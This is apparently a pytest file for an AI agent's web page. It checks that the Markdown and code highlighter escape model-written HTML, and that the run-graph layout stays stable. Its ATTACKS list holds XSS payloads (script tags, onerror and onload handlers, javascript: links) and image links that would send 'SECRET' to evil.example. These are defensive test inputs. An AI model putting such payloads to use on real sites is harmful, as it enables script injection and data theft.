"""Lesson 54: the page's Markdown and code highlighting, run in Node: model text must never become HTML of its own."""
import json
import re
import shutil
import subprocess
from pathlib import Path

import pytest

NODE = shutil.which("node")
SCRIPT = Path(__file__).resolve().parents[1] / "opengo" / "web" / "static" / "markdown.js"
RUN = """
const fs = require("fs"), vm = require("vm");
const page = {}; vm.createContext(page);
vm.runInContext(fs.readFileSync(process.argv[1], "utf8"), page);
const calls = JSON.parse(fs.readFileSync(0, "utf8"));
process.stdout.write(JSON.stringify(calls.map(([fn, ...args]) => page[fn](...args))));
"""
TAGS = {"p", "br", "strong", "em", "del", "code", "pre", "a", "span", "ul", "ol", "li", "h1", "h2", "h3", "h4", "hr", "blockquote",
        "table", "tr", "th", "td"}
pytestmark = pytest.mark.skipif(NODE is None, reason="needs Node.js to run the page's script")


def run(*calls):
    done = subprocess.run([NODE, "-e", RUN, str(SCRIPT)], input=json.dumps(calls), capture_output=True, text=True, encoding="utf-8", check=True)
    return json.loads(done.stdout)


def only_our_tags(html: str) -> None:
    for tag, attrs in re.findall(r"<\s*/?\s*([a-zA-Z0-9]+)([^>]*)>", html):
        assert tag.lower() in TAGS, tag
        assert re.fullmatch(r'(\s+[a-z]+="[^"]*")*\s*', attrs), attrs       # nothing but name="value" pairs (a quote in a value is &quot;)
        pairs = dict(re.findall(r'\s+([a-z]+)="([^"]*)"', attrs))
        assert set(pairs) <= {"class", "href", "target", "rel", "start"}, attrs
        assert re.match(r"https?://", pairs.get("href", "https://")) and pairs.get("start", "1").isdigit(), attrs


ATTACKS = [
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "hello <b onclick=alert(1)>bold</b>",
    "[click](javascript:alert(1))",
    "[click](https://a.example/\"onmouseover=\"alert(1))",
    "![logo](https://evil.example/collect?d=SECRET)",
    "```html\n</code></pre><script>alert(1)</script>\n```",
    "| a | b |\n|---|---|\n| <svg onload=alert(1)> | `<i>` |",
    "> <iframe src=https://evil.example>",
    "- <a href=javascript:alert(1)>x</a>",
    "\u0000" + "0" + "\u0000 and `code`",
    "**<style>body{display:none}</style>**",
]


def test_model_text_never_becomes_html_of_its_own():
    for text, html in zip(ATTACKS, run(*[["md", a] for a in ATTACKS]), strict=True):
        only_our_tags(html)             # any "<script", "onerror=" left is text: the tags were escaped
        assert "<script" not in html and "<img" not in html, text


def test_pictures_are_never_fetched_and_links_open_safely():
    picture, link = run(["md", "![logo](https://evil.example/x.png?d=SECRET)"], ["md", "[docs](https://docs.python.org/3/)"])
    assert "<img" not in picture and "[image: logo]" in picture and "evil.example" not in picture
    assert link == '<p><a href="https://docs.python.org/3/" target="_blank" rel="noopener noreferrer">docs</a></p>'


def test_the_markdown_an_agent_writes():
    html = run(["md", "# Title\nSome **bold**, *em* and `code`.\n\n- one\n- two\n\n1. first\n\n| a | b |\n|---|---|\n| 1 | 2 |\n\n> ½ + x²\n\n```py\nx = 1\n```"])[0]
    assert html.startswith("<h1>Title</h1><p>Some <strong>bold</strong>, <em>em</em> and <code>code</code>.</p>")
    assert "<ul><li>one</li><li>two</li></ul><ol><li>first</li></ol>" in html
    assert "<table><tr><th>a</th><th>b</th></tr><tr><td>1</td><td>2</td></tr></table>" in html
    assert "<blockquote><p>½ + x²</p></blockquote>" in html and '<span class="n">1</span>' in html


def test_a_numbered_list_with_blank_lines_is_one_list():
    """Models often write "1. a", a blank line, "2. b": each became its own list numbered 1 (seen live, Lesson 55)."""
    one, later = run(["md", "1. first\n\n2. second\n\n3. third"], ["md", "4. four\n5. five"])
    assert one == "<ol><li>first</li><li>second</li><li>third</li></ol>"
    assert later == '<ol start="4"><li>four</li><li>five</li></ol>'


def test_code_is_highlighted_and_still_escaped():
    py, js = run(["highlight", 'def f(x):  # say "<hi>"\n    return "<b>"', "py"], ["highlight", "const a = '<x>'; // </pre>", "js"])
    assert '<span class="k">def</span> <span class="f">f</span>' in py and '<span class="c"># say &quot;&lt;hi&gt;&quot;</span>' in py
    assert '<span class="s">&quot;&lt;b&gt;&quot;</span>' in py and "<b>" not in py
    assert "&lt;x&gt;" in js and "</pre>" not in js
    only_our_tags(py + js)


# --- the board: the run graph's layout (Lesson 60, redrawn as a Go board) ---------------------------------------------------

GRAPH = Path(__file__).resolve().parents[1] / "opengo" / "web" / "static" / "graph.js"
SCENARIO = """
const fs = require("fs"), vm = require("vm");
const page = {}; vm.createContext(page);
vm.runInContext(fs.readFileSync(process.argv[1], "utf8"), page);
const L = page.makeLayout(), seen = [];
const snap = () => [...L.nodes.values()].map((n) => [n.id, n.x, n.y]);
for (let r = 0; r < Number(process.argv[2]); r++) {
  L.add("r" + r, "request", r ? "r" + (r - 1) : null);
  if (r === 1) seen.push(snap());
  for (let k = 0; k < 6; k++) L.add(`t${r}-${k}`, "tool", "r" + r);
  if (r % 3 === 0) {
    L.add(`d${r}`, "tool", "r" + r);
    L.add(`a${r}`, "agent", `d${r}`);
    for (let k = 0; k < 14; k++) L.add(`s${r}-${k}`, "tool", `a${r}`);
  }
  L.add(`ans${r}`, "answer", "r" + r);
}
const nodes = [...L.nodes.values()].map((n) => ({id: n.id, kind: n.kind, number: n.number, col: n.col, row: n.row, x: n.x, y: n.y, from: n.from && n.from.id}));
process.stdout.write(JSON.stringify({nodes, first: seen[0], rows: L.rows}));
"""


def layout(requests: int) -> dict:
    done = subprocess.run([NODE, "-e", SCENARIO, str(GRAPH), str(requests)], capture_output=True, text=True, encoding="utf-8", check=True)
    return json.loads(done.stdout)


def test_a_stone_never_moves_and_never_shares_its_point():
    out = layout(20)
    nodes = {n["id"]: n for n in out["nodes"]}
    assert len(nodes) == 20 * 8 + 7 * 16                        # requests, 6 calls and an answer each; 7 delegations with 14 calls
    for node_id, x, y in out["first"]:                          # where they were when the second request started: still there
        assert (nodes[node_id]["x"], nodes[node_id]["y"]) == (x, y)
    assert len({(n["col"], n["row"]) for n in nodes.values()}) == len(nodes)
    assert all(0 <= n["col"] < 9 and 0 <= n["row"] < out["rows"] for n in nodes.values())


def test_your_stones_run_down_the_left_edge_and_every_step_touches_the_one_before():
    out = layout(20)["nodes"]
    nodes = {n["id"]: n for n in out}
    assert all((n["col"] == 0) == (n["kind"] == "request") for n in out)
    for n in out:
        if n["kind"] != "request":
            before = nodes[n["from"]]
            assert abs(n["col"] - before["col"]) + abs(n["row"] - before["row"]) == 1, n["id"]


def test_steps_are_numbered_and_a_sub_agents_own_calls_are_not():
    """A reload doesn't bring a sub-agent's calls back: numbered, they would shift every number after them."""
    out = layout(4)["nodes"]
    assert [n["number"] for n in out if n["number"]] == list(range(1, 4 * 7 + 2 + 1))
    assert all((n["number"] is None) == (n["kind"] in ("sub", "agent", "answer")) for n in out)
    assert {n["kind"] for n in out if n["id"].startswith("s")} == {"sub"}


def test_the_page_style_leaves_the_labels_anchors_to_the_layout():
    """A `text-anchor` in app.css beats the attribute graph.js sets (found in the browser, Lesson 60)."""
    css = (GRAPH.parent / "app.css").read_text(encoding="utf-8")
    assert "text-anchor" not in re.sub(r"/\*.*?\*/", "", css, flags=re.S)


def test_the_graph_layout_is_deterministic():
    assert layout(5) == layout(5)


def test_the_page_queues_while_busy_and_sends_a_reason_with_no():
    """upgrade U12 / U11: Enter while busy posts (only a /command is held back), the queue is drawn and removable, No carries its reason."""
    js = (GRAPH.parent / "app.js").read_text(encoding="utf-8")
    assert 'busy && words.startsWith("/")' in js and "/api/unqueue" in js and 'case "queue"' in js and "state.queue" in js
    assert "reason" in js and "No, do this instead" in js


def test_the_page_can_close_a_file_and_answers_with_the_keyboard():
    """Esc closes the drawer, else the open file, else says No; Enter in an empty message box means Yes (focus never moves to a button); the file has a close button."""
    root = GRAPH.parent
    js, page = (root / "app.js").read_text(encoding="utf-8"), (root / "index.html").read_text(encoding="utf-8")
    assert 'id="file-close"' in page and 'ev.key !== "Escape"' in js and "closeFile()" in js and "waiting.yes.click()" in js and "yes.focus" not in js
    assert "Always allow" in js and "if (e.always)" in js
    assert "innerHTML" not in js.split("function closeFile")[1].split("function selectTab")[0]       # built with textContent


def test_the_page_shows_the_verdict_on_a_fix_under_the_answer():
    """It went to the Event Log only: the one line the model can't write itself was the hardest one to find."""
    js = (GRAPH.parent / "app.js").read_text(encoding="utf-8")
    assert 'case "fix_proof"' in js and "showVerdict(verdict, id)" in js and '"Proved" : "Not proved"' in js
